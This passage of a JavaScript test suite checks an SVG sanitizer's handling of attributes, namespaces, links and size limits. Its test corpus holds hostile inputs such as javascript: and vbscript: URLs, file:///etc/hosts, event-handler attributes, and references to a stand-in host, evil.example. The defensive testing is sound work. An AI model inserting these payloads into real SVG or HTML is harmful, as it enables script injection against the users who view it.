  if (leaked.length === 0) { passed++; console.log("  ✅ custom-property declaration rejected in every position"); }
  else { failed++; console.log("  ❌ custom-property declaration accepted — " + JSON.stringify(leaked)); }
}
// Text/geometry properties real diagram SVG uses must not be collateral damage of
// the property allowlist (rejection is whole-attribute, so one miss blanks it all).
{
  const out = sanitizeSvgMarkup('<text style="fill:#fff;text-transform:uppercase;text-shadow:0 1px 2px #000;line-height:1.4;cursor:pointer">A</text>');
  const keeps = /text-transform:uppercase/.test(out) && /text-shadow/.test(out) && /cursor:pointer/.test(out);
  if (keeps) { passed++; console.log("  ✅ common text/interaction properties allowlisted (no whole-attribute loss)"); }
  else { failed++; console.log("  ❌ legitimate text properties dropped — output: " + out); }
}
{
  const out = sanitizeSvgMarkup('<rect style="fill:url(#grad);clip-path:url(#c);mask:url(#m);filter:url(#f)"/>');
  const keeps = /url\(#grad\)/.test(out) && /url\(#c\)/.test(out) && /url\(#m\)/.test(out) && /url\(#f\)/.test(out);
  if (keeps) { passed++; console.log("  ✅ same-document url(#fragment) refs preserved in inline style"); }
  else { failed++; console.log("  ❌ inline-style fragment refs dropped — output: " + out); }
}

// EVERY allowlisted property gets a positive control, derived from the real Set
// rather than a hand-listed sample: rejection is whole-attribute, so silently
// dropping one entry costs an element all of its paint, and a hand-written list
// covered only a fraction of them. Driving the loop off SVG_STYLE_PROPS itself
// means an entry removed in a future edit fails here immediately, and a new entry
// is covered the moment it is added. `inherit` is a CSS-wide keyword valid on
// every property, so this isolates the PROPERTY half of the gate from any
// per-property value grammar.
{
  const rejected = [];
  for (const prop of SVG_STYLE_PROPS) {
    const out = sanitizeSvgMarkup(`<rect width="10" height="10" fill="red" style="${prop}:inherit"/>`);
    if (!new RegExp(`style="${prop.replace(/[-]/g, "-")}:inherit"`).test(out)) rejected.push(prop);
  }
  if (rejected.length === 0) {
    passed++; console.log(`  ✅ all ${SVG_STYLE_PROPS.size} allowlisted style properties survive the gate (no silent drop)`);
  } else {
    failed++; console.log(`  ❌ allowlisted property rejected by the gate: ${JSON.stringify(rejected)}`);
  }
}
// Positive: legitimate same-document refs + click links must survive
// (NB: <use> is intentionally absent from SVG_ALLOWED_TAGS — cross-doc ref XSS,
// Cure53 #283 — so a #fragment ref is asserted on allowed elements only.)
const keepRef = sanitizeSvgMarkup('<rect fill="url(#grad)" filter="url(#blur)" clip-path="url(#c)"/>');
if (/url\(#grad\)/.test(keepRef) && /url\(#blur\)/.test(keepRef) && /url\(#c\)/.test(keepRef)) {
  passed++; console.log("  ✅ url(#fragment) paint/filter/clip-path refs preserved");
} else { failed++; console.log("  ❌ fragment refs preserved — output:", keepRef); }

const keepLink = sanitizeSvgMarkup('<a href="https://example.com/x"><text>hi</text></a>');
if (/href="https:\/\/example\.com\/x"/.test(keepLink)) {
  passed++; console.log("  ✅ <a> click link (https) preserved");
} else { failed++; console.log("  ❌ <a> click link preserved — output:", keepLink); }

const keepImg = sanitizeSvgMarkup('<image href="#sym"/>');
if (/href="#sym"/.test(keepImg)) {
  passed++; console.log("  ✅ <image href=#fragment> preserved");
} else { failed++; console.log("  ❌ <image href=#fragment> preserved — output:", keepImg); }

// UI integrity: the app queries its own data-* markers (open modal, zoom
// overlay, editor overlay, export plumbing). Deck SVG must not carry any data-*
// attribute, in either spelling, on the root <svg> or on a child. The element
// itself must survive (a dropped element would make this check vacuous).
{
  const cases = [
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" data-vela-modal=""><rect data-vela-zoom="" data-editor-overlay="x" width="5" height="5"/></svg>',
    '<g data-block-type="text" data-pdf-link="https://example.com/"><rect width="1" height="1"/></g>',
    '<rect xmlns:q="urn:q" q:data-vela-modal="" width="1" height="1"/>',
  ];
  const leaked = cases.filter((p) => {
    const out = sanitizeSvgMarkup(p);
    if (!/<rect/i.test(out)) return true;
    const d = new JSDOM(`<!doctype html><body><div>${out}</div></body>`).window.document;
    return Array.from(d.querySelectorAll("*")).some((el) => Array.from(el.attributes).some((a) => /(^|:)data-/i.test(a.name)));
  });
  if (leaked.length === 0) { passed++; console.log("  ✅ data-* attributes dropped from deck SVG (app marker forgery)"); }
  else { failed++; console.log("  ❌ data-* attribute survived: " + JSON.stringify(leaked.map((c) => sanitizeSvgMarkup(c)))); }
}

// UI integrity: class would let deck SVG opt into the app's global stylesheet
// rules (a hover transform on the root <svg>, which SVG_ROOT_BLOCKED forbids as
// an attribute); role / aria-* / tabindex / autofocus let it take focus and pose
// as an app widget. Drop all of them, in both spellings, on the root and on
// children. id stays: url(#id) paint refs need it. The element must survive.
{
  const cases = [
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" class="status-btn" role="tree" tabindex="0" autofocus="" aria-modal="true"><rect class="x" role="button" aria-label="Delete" tabindex="-1" width="5" height="5"/></svg>',
    '<g CLASS="slide-nav-btn" Role="dialog" TabIndex="0" AutoFocus="" Aria-Hidden="false"><rect width="1" height="1"/></g>',
    '<rect xmlns:q="urn:q" q:class="a" q:role="tree" q:aria-label="x" q:tabindex="0" width="1" height="1"/>',
  ];
  const leaked = cases.filter((p) => {
    const out = sanitizeSvgMarkup(p);
    if (!/<rect/i.test(out)) return true;
    const d = new JSDOM(`<!doctype html><body><div>${out}</div></body>`).window.document;
    return Array.from(d.querySelectorAll("*")).some((el) => Array.from(el.attributes).some((a) => /(^|:)(class|role|tabindex|autofocus|aria-[^:]*)$/i.test(a.name)));
  });
  if (leaked.length === 0) { passed++; console.log("  ✅ class/role/aria-*/tabindex/autofocus dropped from deck SVG (app chrome tie-in)"); }
  else { failed++; console.log("  ❌ chrome-tie attribute survived: " + JSON.stringify(leaked.map((c) => sanitizeSvgMarkup(c)))); }
  const idOut = sanitizeSvgMarkup('<defs><linearGradient id="g1"><stop offset="0" stop-color="#f00"/></linearGradient></defs><rect class="n" fill="url(#g1)" width="1" height="1"/>');
  if (/id="g1"/.test(idOut) && /fill="url\(#g1\)"/.test(idOut) && !/class=/.test(idOut)) { passed++; console.log("  ✅ id + url(#id) gradient ref kept while class is dropped"); }
  else { failed++; console.log("  ❌ id/url(#id) kept — output:", idOut); }
}

// Reserved host namespace: an id in the app's own `__vela` global namespace is
// dropped (second layer behind the typed host-flag reads); the element and
// every other id survive, so internal references keep working.
{
  const cases = [
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" id="__velaAgentReady"><rect id="__velaTestMode" width="5" height="5"/></svg>',
    '<g ID="__VelaSaveState"><rect width="1" height="1"/></g>',
    '<rect xmlns:q="urn:q" q:id="__velaAgentInfo" width="1" height="1"/>',
  ];
  const leaked = cases.filter((p) => {
    const out = sanitizeSvgMarkup(p);
    if (!/<rect/i.test(out)) return true;
    const d = new JSDOM(`<!doctype html><body><div>${out}</div></body>`).window.document;
    return Array.from(d.querySelectorAll("*")).some((el) => Array.from(el.attributes).some((a) => /(^|:)id$/i.test(a.name) && /^__vela/i.test(a.value)));
  });
  if (leaked.length === 0) { passed++; console.log("  ✅ ids in the reserved host namespace dropped from deck SVG"); }
  else { failed++; console.log("  ❌ reserved id survived: " + JSON.stringify(leaked.map((c) => sanitizeSvgMarkup(c)))); }
  const keep = sanitizeSvgMarkup('<defs><clipPath id="_x31_"><rect width="1" height="1"/></clipPath><linearGradient id="vela"><stop offset="0" stop-color="#f00"/></linearGradient></defs><rect clip-path="url(#_x31_)" fill="url(#vela)" width="1" height="1"/>');
  if (/id="_x31_"/.test(keep) && /id="vela"/.test(keep) && /url\(#_x31_\)/.test(keep) && /url\(#vela\)/.test(keep)) { passed++; console.log("  ✅ other ids and their url(#id) references are kept"); }
  else { failed++; console.log("  ❌ non-reserved id or reference lost — output:", keep); }
}

// ── v13.95: attribute pass decides on namespace + local name, by allowlist ──
// The sanitized string has TWO readers: the HTML parser at the render sink and
// XML consumers (PPTX/standalone exports, the data-URI image path). The checks
// above look at the HTML view. xmlViewProblems looks at the XML view, where
// namespaces are resolved, and states the invariant every output must hold:
// only unprefixed SVG-namespace elements; only no-namespace attributes from the
// allowlist, an `xlink:href` same-document reference, xml:space / xml:lang, and
// the two standard namespace declarations; no handler name; every href either a
// same-document reference or (on <a> only) a value the canonical link gate
// returns unchanged; target / rel only on an <a> with such an external link, and
// only with the two constant values the sanitizer writes.
const NS = { svg: "http://www.w3.org/2000/svg", xlink: "http://www.w3.org/1999/xlink", xml: "http://www.w3.org/XML/1998/namespace", xmlns: "http://www.w3.org/2000/xmlns/" };
const { SVG_ALLOWED_ATTRS, sanitizeUrl } = sandbox.module.exports;
const parseXml = (s) => new dom.window.DOMParser().parseFromString(s, "image/svg+xml");
const allEls = (d) => Array.from(d.querySelectorAll("*"));
function xmlViewProblems(out) {
  if (!out) return [];
  const d = parseXml(out);
  if (d.querySelector("parsererror")) return ["output is not well-formed XML"];
  const problems = [];
  for (const el of allEls(d)) {
    if (el.prefix || el.namespaceURI !== NS.svg) problems.push(`element ${el.nodeName}`);
    const tag = el.localName.toLowerCase();
    for (const a of el.attributes) {
      const local = a.localName.toLowerCase();
      const bad = () => problems.push(`${el.nodeName} ${a.name}="${a.value}"`);
      if (local.startsWith("on")) { bad(); continue; }
      if (a.namespaceURI === null) {
        if (a.name === "target" || a.name === "rel") {
          const href = el.getAttribute("href") || "#";
          if (tag !== "a" || href.startsWith("#") || a.value !== (a.name === "target" ? "_blank" : "noopener noreferrer")) bad();
        } else if (!SVG_ALLOWED_ATTRS.has(local) && !(local === "type" && tag.startsWith("fe"))) bad();
        else if (local === "href" && !a.value.startsWith("#") && !(tag === "a" && sanitizeUrl(a.value) === a.value)) bad();
      } else if (a.namespaceURI === NS.xlink) {
        if (a.name !== "xlink:href" || !a.value.startsWith("#")) bad();
      } else if (a.namespaceURI === NS.xml) {
        if (a.name !== "xml:space" && a.name !== "xml:lang") bad();
      } else if (a.namespaceURI === NS.xmlns) {
        if (!(a.name === "xmlns" && a.value === NS.svg) && !(a.name === "xmlns:xlink" && a.value === NS.xlink)) bad();
      } else bad();
    }
  }
  return problems;
}
function report(label, problems) {
  if (problems.length === 0) { passed++; console.log("  ✅ " + label); }
  else { failed++; console.log("  ❌ " + label + ": " + JSON.stringify(problems.slice(0, 6))); }
}

// Namespace/prefix corpus: every way a document can spell an attribute or an
// element through a prefix of its own choosing, plus foreign vocabularies.
{
  const E = "https://evil.example/x";
  const corpus = [
    `<svg xmlns="${NS.svg}" xmlns:x="${NS.xlink}"><image x:href="${E}" width="1" height="1"/><rect/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:x="${NS.xlink}"><filter id="f"><feImage x:href="${E}"/></filter><rect filter="url(#f)" width="1" height="1"/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:x="${NS.xlink}"><a x:href="javascript:void 0"><rect width="1" height="1"/></a></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:x="${NS.xlink}"><a x:href="${E}"><rect width="1" height="1"/></a></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:x="${NS.xlink}"><image x:HREF="${E}" width="1" height="1"/><rect/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:xlink="${NS.xlink}"><image xlink:href="${E}" xlink:show="new" xlink:actuate="onLoad" xlink:title="t" width="1" height="1"/><rect/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:s="${NS.svg}"><rect s:style="fill:url(${E})" s:onload="void 0" s:filter="url(${E}#a)" s:href="${E}" width="1" height="1"/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:s="${NS.svg}"><s:rect onload="void 0" width="1" height="1"/><s:image href="${E}"/><rect/></svg>`,
    `<s:svg xmlns:s="${NS.svg}"><s:rect width="1" height="1"/></s:svg><rect/>`,
    `<svg xmlns="${NS.svg}" xml:base="${E}/"><rect fill="url(#g)" width="1" height="1"/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:ev="http://www.w3.org/2001/xml-events"><rect ev:event="click" ev:handler="#h" width="1" height="1"/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:h="http://www.w3.org/1999/xhtml"><rect h:onclick="void 0" h:href="${E}" h:src="${E}" width="1" height="1"/></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:xlink="urn:not-xlink"><rect xlink:href="${E}" width="1" height="1"/></svg>`,
    `<rect xmlns:q="urn:q" q:href="${E}" q:style="x" q:onclick="void 0" width="1" height="1"/>`,
    `<g xmlns:x="${NS.xlink}" xmlns:y="${NS.xlink}"><image x:href="${E}" y:HREF="#ok"/><rect/></g>`,
  ];
  const problems = [];
  for (const p of corpus) {
    const out = sanitizeSvgMarkup(p);
    if (!/<rect/i.test(out)) problems.push("benign <rect> lost (check would be vacuous): " + p.slice(0, 60));
    if (/evil\.example|xml:base|xml-events|urn:/.test(out)) problems.push("foreign reference kept: " + out.slice(0, 120));
    problems.push(...xmlViewProblems(out));
    const why = isDangerous(out);
    if (why) problems.push("html view: " + why);
  }
  report("prefix-alias / foreign-namespace corpus: XML view holds the invariant", problems);
}

// A same-document XLink reference keeps working, and an aliased prefix is
// re-emitted under the standard one. An unused xlink declaration is dropped.
{
  const std = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" xmlns:xlink="${NS.xlink}"><defs><path id="p" d="M0 0h9"/></defs><text><textPath xlink:href="#p">t</textPath></text></svg>`);
  const alias = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" xmlns:x="${NS.xlink}"><defs><path id="p" d="M0 0h9"/></defs><text><textPath x:href="#p">t</textPath></text></svg>`);
  const unused = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" xmlns:xlink="${NS.xlink}" xml:space="preserve" xml:lang="en"><rect width="1" height="1"/></svg>`);
  const problems = [...xmlViewProblems(std), ...xmlViewProblems(alias), ...xmlViewProblems(unused)];
  if (!/xlink:href="#p"/.test(std)) problems.push("standard xlink:href=#id lost: " + std);
  if (!/xlink:href="#p"/.test(alias) || /x:href|xmlns:x=/.test(alias)) problems.push("alias not normalized: " + alias);
  if (/xmlns:xlink/.test(unused) || !/xml:space="preserve"/.test(unused) || !/xml:lang="en"/.test(unused)) problems.push("unused declaration kept, or xml:space/xml:lang lost: " + unused);
  report("same-document xlink:href kept, alias normalized, unused xlink declaration dropped", problems);
}

// <a href> uses the canonical link gate (sanitizeUrl) — one gate, not a second
// weaker copy — and carries no navigation attribute other than href.
{
  const values = [
    "https://example.com/a?b=1#c", "http://example.com", "mailto:a@example.com", "#local",
    "//evil.example/x", "\\\\evil.example\\x", "/\\evil.example", "https:evil.example", "https:/evil.example",
    "evil.example/x", "./x", "x", "tel:+100", "ftp://evil.example/", "javascript:void 0", "java\tscript:void 0",
    " data:text/html,x", "vbscript:x", "file:///etc/hosts", "blob:https://evil.example/1", "HTTPS://EXAMPLE.com/A",
  ];
  const problems = [];
  for (const v of values) {
    const esc = v.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/\t/g, "&#9;");
    const out = sanitizeSvgMarkup(`<a href="${esc}"><rect width="1" height="1"/></a>`);
    if (!/<rect/.test(out)) { problems.push("anchor content lost for " + JSON.stringify(v)); continue; }
    const a = parseXml(out).querySelector("a");
    const got = a ? a.getAttribute("href") : null;
    const want = v.startsWith("#") ? v : (sanitizeUrl(v) || null);
    if (got !== want) problems.push(`${JSON.stringify(v)} -> ${JSON.stringify(got)}, canonical gate says ${JSON.stringify(want)}`);
    problems.push(...xmlViewProblems(out));
  }
  if (sanitizeSvgMarkup('<a href="https://example.com/"><rect/></a>').indexOf('href="https://example.com/"') < 0) problems.push("plain https link lost (positive control)");
  report("<a href> agrees with the canonical link gate on every form", problems);

  const nav = sanitizeSvgMarkup('<a href="https://example.com/" ping="https://example.com/p" target="_top" download="x" rel="opener" referrerpolicy="unsafe-url" hreflang="en" type="text/html" fill="red"><rect width="1" height="1"/></a>');
  const navLeak = /\b(ping|download|referrerpolicy|hreflang|type)=/.test(nav) || !/href="https:\/\/example\.com\/"/.test(nav) || !/fill="red"/.test(nav);
  report("<a> keeps href + presentation attributes only", navLeak ? [nav] : xmlViewProblems(nav));

  // target / rel: a deck value never survives. An external link gets the two
  // constants (a click opens a new tab and does not replace the app page); a
  // same-document link and an <a> with no kept link get neither.
  const navAttrs = (mk) => { const a = parseXml(sanitizeSvgMarkup(mk)).querySelector("a"); return a ? Array.from(a.attributes).map((x) => `${x.name}=${x.value}`).join(" ") : "(no <a>)"; };
  const CONST = "href=https://example.com/ target=_blank rel=noopener noreferrer";
  const navCases = [
    ['<a href="https://example.com/"><rect/></a>', CONST],
    ['<a target="_top" rel="opener" href="https://example.com/"><rect/></a>', CONST],
    ['<a target="_blank" rel="noopener noreferrer" href="https://example.com/"><rect/></a>', CONST],
    ['<a TARGET="_blank" target="_self" REL="noopener noreferrer" href="https://example.com/"><rect/></a>', CONST],
    ['<a href="#local" target="_blank" rel="noopener noreferrer"><rect/></a>', "href=#local"],
    ['<a href="javascript:void 0" target="_blank" rel="noopener noreferrer"><rect/></a>', ""],
    ['<a target="_blank" rel="noopener noreferrer"><rect/></a>', ""],
  ];
  const navProblems = [];
  for (const [mk, want] of navCases) { const got = navAttrs(mk); if (got !== want) navProblems.push(`${mk} -> ${got}`); navProblems.push(...xmlViewProblems(sanitizeSvgMarkup(mk))); }
  const g = sanitizeSvgMarkup('<g target="_blank" rel="noopener noreferrer"><rect/></g>');
  if (/target|rel=/.test(g)) navProblems.push("target / rel kept on a non-anchor: " + g);
  report("<a> target / rel: constants on an external link only, never a deck value", navProblems);

  // A same-document reference with leading white space is written back trimmed
  // (the emitted value is the value that was judged).
  const trimmed = [
    parseXml(sanitizeSvgMarkup('<a href=" &#9;&#10;#frag"><rect/></a>')).querySelector("a").getAttribute("href"),
    parseXml(sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" xmlns:xlink="${NS.xlink}"><defs><path id="p" d="M0 0h9"/></defs><text><textPath xlink:href="  #p">t</textPath></text></svg>`)).querySelector("textPath").getAttributeNS(NS.xlink, "href"),
  ];
  report("href fragment with leading white space is written back trimmed", trimmed.join("|") === "#frag|#p" ? [] : [JSON.stringify(trimmed)]);
}

// Conditional-processing attributes are inert and decide which <switch> branch
// renders: they are kept verbatim so the branch choice does not change.
{
  const sw = `<svg xmlns="${NS.svg}"><switch><g requiredExtensions="urn:example:not-supported"><text>A</text></g><g requiredFeatures="http://www.w3.org/TR/SVG11/feature#Shape" systemLanguage="en"><text>B</text></g><g><text>C</text></g></switch></svg>`;
  const gs = Array.from(parseXml(sanitizeSvgMarkup(sw)).querySelectorAll("switch > g")).map((x) => Array.from(x.attributes).map((a) => `${a.name}=${a.value}`).join(" "));
  const want = ["requiredExtensions=urn:example:not-supported", "requiredFeatures=http://www.w3.org/TR/SVG11/feature#Shape systemLanguage=en", ""];
  report("<switch> conditional attributes are kept (same branch choice)", JSON.stringify(gs) === JSON.stringify(want) ? xmlViewProblems(sanitizeSvgMarkup(sw)) : [JSON.stringify(gs)]);
}

// A PREFIXED SVG element is dropped with its subtree. jsdom's serializer does
// not write the prefix, so the element name in the output proves nothing here:
// assert on a marker INSIDE the subtree instead. (The browser UI suite in
// part-uitest2.jsx checks the prefix itself with the real serializer.)
{
  const out = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" xmlns:s="${NS.svg}"><s:g><circle id="inside-prefixed" r="1"/></s:g><g><circle id="inside-plain" r="1"/></g></svg>`);
  report("prefixed SVG element is dropped with its subtree", /inside-plain/.test(out) && !/inside-prefixed/.test(out) ? xmlViewProblems(out) : [out]);
}

// An aliased XLink prefix on an element with no binding in scope: the standard
// declaration is written before the re-emitted attribute, and pass 2 = pass 1.
{
  const out = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}"><defs><path id="p" d="M0 0h9"/></defs><text><textPath startOffset="1" xmlns:q="${NS.xlink}" q:href="#p">t</textPath></text></svg>`);
  const problems = xmlViewProblems(out);
  const d = out.indexOf("xmlns:xlink="), h = out.indexOf('xlink:href="#p"');
  if (d < 0 || h < 0 || d > h) problems.push("declaration missing or after the attribute: " + out);
  if (sanitizeSvgMarkup(out) !== out) problems.push("not idempotent: " + out + " => " + sanitizeSvgMarkup(out));
  report("aliased XLink href: declaration first, second pass changes nothing", problems);
}

// Work bounds. Sanitizing must cost time in proportion to the input. An
// element above the per-element attribute bound is dropped with its subtree
// before any per-attribute work; markup above the size bounds is rejected.
// The time budget is RELATIVE to a plain parse of the same input in this
// process (jsdom's own parser is slow on wide elements, and CI machines differ),
// so it catches a sanitizer that does much more work than one pass, not a slow
// machine. The absolute time proof runs in the real browser (UI suite
// "SVG work bounds" in part-uitest2.jsx).
{
  const junk = (n) => `<svg xmlns="${NS.svg}"><g ${Array.from({ length: n }, (_, i) => `j${i}="x"`).join(" ")}><circle id="inside" r="1"/></g><rect width="1" height="1"/></svg>`;
  const problems = [];
  const names = [...SVG_ALLOWED_ATTRS].filter((n) => !/^(?:id|style|href)$/.test(n)).slice(0, 63);
  const atBound = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}"><g ${names.map((n) => `${n}="1"`).join(" ")}><circle id="inside" r="1"/></g></svg>`);
  const keptG = atBound ? parseXml(atBound).querySelector("g") : null;
  if (!keptG || keptG.attributes.length !== 63 || !/id="inside"/.test(atBound)) problems.push("benign element with 63 attributes must be kept whole: " + atBound.slice(0, 120));
  const over = sanitizeSvgMarkup(junk(65));
  if (/id="inside"/.test(over) || /<g/.test(over) || !/<rect/.test(over)) problems.push("element over the attribute bound must be dropped with its subtree, sibling kept: " + over.slice(0, 160));
  const timed = (label, markup) => {
    let t = Date.now(); parseXml(markup); const parseMs = Date.now() - t;
    t = Date.now(); const r = sanitizeSvgMarkup(markup); const ms = Date.now() - t;
    if (ms > 10 * parseMs + 1000) problems.push(`${label}: ${ms} ms, a plain parse takes ${parseMs} ms`);
    return r;
  };
  const big = timed("one element, 5,000 attributes", junk(5000));
  if (/id="inside"/.test(big) || !/<rect/.test(big)) problems.push("5,000-attribute element not dropped");
  const many = timed("60,000 elements", `<svg xmlns="${NS.svg}">${"<g/>".repeat(60000)}<rect/></svg>`);
  if (many !== "") problems.push("markup above the element bound must be rejected whole");
  const long = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}"><text>${"a".repeat(1000001)}</text><rect/></svg>`);
  if (long !== "") problems.push("markup above the length bound must be rejected");
  const fits = timed("2,000 kept siblings", `<svg xmlns="${NS.svg}">${'<rect width="1" height="1" fill="#000"/>'.repeat(2000)}</svg>`);
  if ((fits.match(/<rect/g) || []).length !== 2000) problems.push("2,000 benign siblings must all be kept");
  // Namespace declarations: the parser cost grows with (elements) x
  // (declarations in scope), so markup above that product is rejected from
  // its text, before the parse. One declaration per referencing element (what
  // a serializer writes for a fragment) is ordinary content and must be kept.
  const nsFlood = (n, per) => { let open = "", close = ""; for (let k = 0; k < n / per; k++) { open += "<g" + Array.from({ length: per }, (_, i) => ` xmlns:p${k * per + i}="urn:u${i}"`).join("") + ">"; close += "</g>"; } return `<svg xmlns="${NS.svg}">${open}${"<g/>".repeat(n)}${close}<rect/></svg>`; };
  for (const [n, per] of [[1500, 1500], [1500, 60], [1500, 1]]) if (sanitizeSvgMarkup(nsFlood(n, per)) !== "") problems.push(`namespace-declaration flood (${n} declarations, ${per} per element) must be rejected`);
  const uses = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}"><defs><path id="p" d="M0 0h9"/></defs>${`<text><textPath xmlns:xlink="${NS.xlink}" xlink:href="#p">t</textPath></text>`.repeat(200)}</svg>`);
  if ((uses.match(/xlink:href="#p"/g) || []).length !== 200) problems.push("200 references with one declaration each must be kept");
  const inkscape = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" xmlns:svg="${NS.svg}" xmlns:xlink="${NS.xlink}" xmlns:inkscape="urn:example:i" xmlns:sodipodi="urn:example:s" xmlns:dc="urn:example:dc" xmlns:cc="urn:example:cc" xmlns:rdf="urn:example:rdf">${'<rect width="1" height="1"/>'.repeat(5000)}</svg>`);
  if ((inkscape.match(/<rect/g) || []).length !== 5000) problems.push("an editor export with several declarations and 5,000 elements must be kept");
  report("work bounds: attribute bound, element bound, length bound, namespace bound, relative time budget", problems);
}
{
}

// XLink declaration: ONE, on the root of the output, and one canonical output
// for every spelling of the same reference. A declaration on each referencing
// element made the output grow by a factor and changed the attribute count a
// second pass reads.
{
  const X = NS.xlink, defs = '<defs><path id="p" d="M0 0h9"/></defs>', problems = [];
  const one = `<svg xmlns="${NS.svg}" xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath></text></svg>`;
  const two = `<svg xmlns="${NS.svg}" xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath><textPath xlink:href="#p">u</textPath></text></svg>`;
  const rootOnly = (out) => allEls(parseXml(out)).every((el, i) => i === 0 || !el.hasAttribute("xmlns:xlink"));
  const stable = (raw) => { const a = sanitizeSvgMarkup(raw), b = sanitizeSvgMarkup(a), c = sanitizeSvgMarkup(b); return a === b && b === c; };
  const forms = [
    ["standard prefix, declared on the root", `<svg xmlns="${NS.svg}" xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath></text></svg>`, one],
    ["standard prefix, declared after the default one is missing", `<svg xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath></text></svg>`, one],
    ["standard prefix, declared on an ancestor", `<svg xmlns="${NS.svg}">${defs}<text xmlns:xlink="${X}"><textPath xlink:href="#p">t</textPath></text></svg>`, one],
    ["standard prefix, declared on the element", `<svg xmlns="${NS.svg}">${defs}<text><textPath xmlns:xlink="${X}" xlink:href="#p">t</textPath></text></svg>`, one],
    ["alias, declared on the root", `<svg xmlns="${NS.svg}" xmlns:x="${X}">${defs}<text><textPath x:href="#p">t</textPath></text></svg>`, one],
    ["alias, declared on an ancestor", `<svg xmlns="${NS.svg}">${defs}<text xmlns:x="${X}"><textPath x:href="#p">t</textPath></text></svg>`, one],
    ["alias, declared on the element", `<svg xmlns="${NS.svg}">${defs}<text><textPath xmlns:x="${X}" x:href="#p">t</textPath></text></svg>`, one],
    ["two different aliases", `<svg xmlns="${NS.svg}" xmlns:x="${X}">${defs}<text xmlns:y="${X}"><textPath x:href="#p">t</textPath><textPath y:href="#p">u</textPath></text></svg>`, two],
    ["standard prefix and an alias", `<svg xmlns="${NS.svg}" xmlns:xlink="${X}">${defs}<text xmlns:y="${X}"><textPath xlink:href="#p">t</textPath><textPath y:href="#p">u</textPath></text></svg>`, two],
    ["one declaration on each of two elements", `<svg xmlns="${NS.svg}">${defs}<text><textPath xmlns:xlink="${X}" xlink:href="#p">t</textPath><textPath xmlns:xlink="${X}" xlink:href="#p">u</textPath></text></svg>`, two],
  ];
  for (const [label, raw, want] of forms) {
    const out = sanitizeSvgMarkup(raw);
    if (out !== want) problems.push(`${label}: not the canonical form: ${out}`);
    if (!stable(raw)) problems.push(`${label}: not stable over 3 passes`);
    problems.push(...xmlViewProblems(out));
  }
  // No root <svg> from the deck: the wrapper is the root and carries the declaration.
  const frag = sanitizeSvgMarkup(`<g xmlns:x="${X}">${defs}<text><textPath x:href="#p">t</textPath></text></g><rect width="1" height="1"/>`);
  if ((frag.match(/xmlns:xlink=/g) || []).length !== 1 || !frag.startsWith(`<svg xmlns="${NS.svg}" xmlns:xlink="${X}">`) || !rootOnly(frag)) problems.push("fragment: declaration not on the wrapper only: " + frag);
  // A nested <svg> never carries it.
  const nested = sanitizeSvgMarkup(`<svg xmlns="${NS.svg}" width="9">${defs}<svg xmlns:xlink="${X}" width="5"><text><textPath xlink:href="#p">t</textPath></text></svg></svg>`);
  if ((nested.match(/xmlns:xlink=/g) || []).length !== 1 || !rootOnly(nested) || !/xlink:href="#p"/.test(nested)) problems.push("nested svg: declaration not on the root only: " + nested);
  if (!stable(`<svg xmlns="${NS.svg}" width="9">${defs}<svg xmlns:xlink="${X}" width="5"><text><textPath xlink:href="#p">t</textPath></text></svg></svg>`)) problems.push("nested svg: not stable");
  // Nothing between the root and a reference can bind the prefix to another
  // namespace: such a declaration is dropped, and so is the attribute that
  // used it. Every xlink:href of the output resolves to the XLink namespace.
  const rebind = [
    `<svg xmlns="${NS.svg}" xmlns:xlink="${X}">${defs}<g xmlns:xlink="urn:other"><text><textPath xlink:href="#p" id="inner">t</textPath></text></g><text><textPath xlink:href="#p">u</textPath></text></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:xlink="urn:other">${defs}<g xlink:href="#p"><text><textPath xmlns:xlink="${X}" xlink:href="#p">t</textPath></text></g></svg>`,
    `<svg xmlns="${NS.svg}" xmlns:x="${X}">${defs}<g xmlns:xlink="urn:other" xmlns:x="urn:other2"><text><textPath x:href="#p" xlink:href="#p">t</textPath></text><g xmlns:x="${X}"><text><textPath x:href="#p">u</textPath></text></g></g></svg>`,
  ];
  for (const raw of rebind) {
    const out = sanitizeSvgMarkup(raw);
    if (!out || /urn:other/.test(out) || !rootOnly(out) || (out.match(/xmlns:xlink=/g) || []).length !== 1) problems.push("rebind: " + out);
    for (const el of allEls(parseXml(out))) for (const a of el.attributes) if (a.name === "xlink:href" && a.namespaceURI !== X) problems.push("rebind: xlink:href outside the XLink namespace: " + out);
    if (!stable(raw)) problems.push("rebind: not stable: " + raw.slice(0, 80));
    problems.push(...xmlViewProblems(out));
  }
  const inner = sanitizeSvgMarkup(rebind[0]);
  if (/id="inner"[^>]*href|href[^>]*id="inner"/.test(inner)) problems.push("rebind: an attribute under the rebound prefix was kept: " + inner);
  report("XLink declaration: once, on the root; one canonical form; no rebinding", problems);
}

// PROPERTY: the sanitizer accepts its own output at every bound edge. The app
// sanitizes again on reload and on render, so an output that the next pass
// rejects is content that disappears later.
{
  const problems = [], X = NS.xlink;
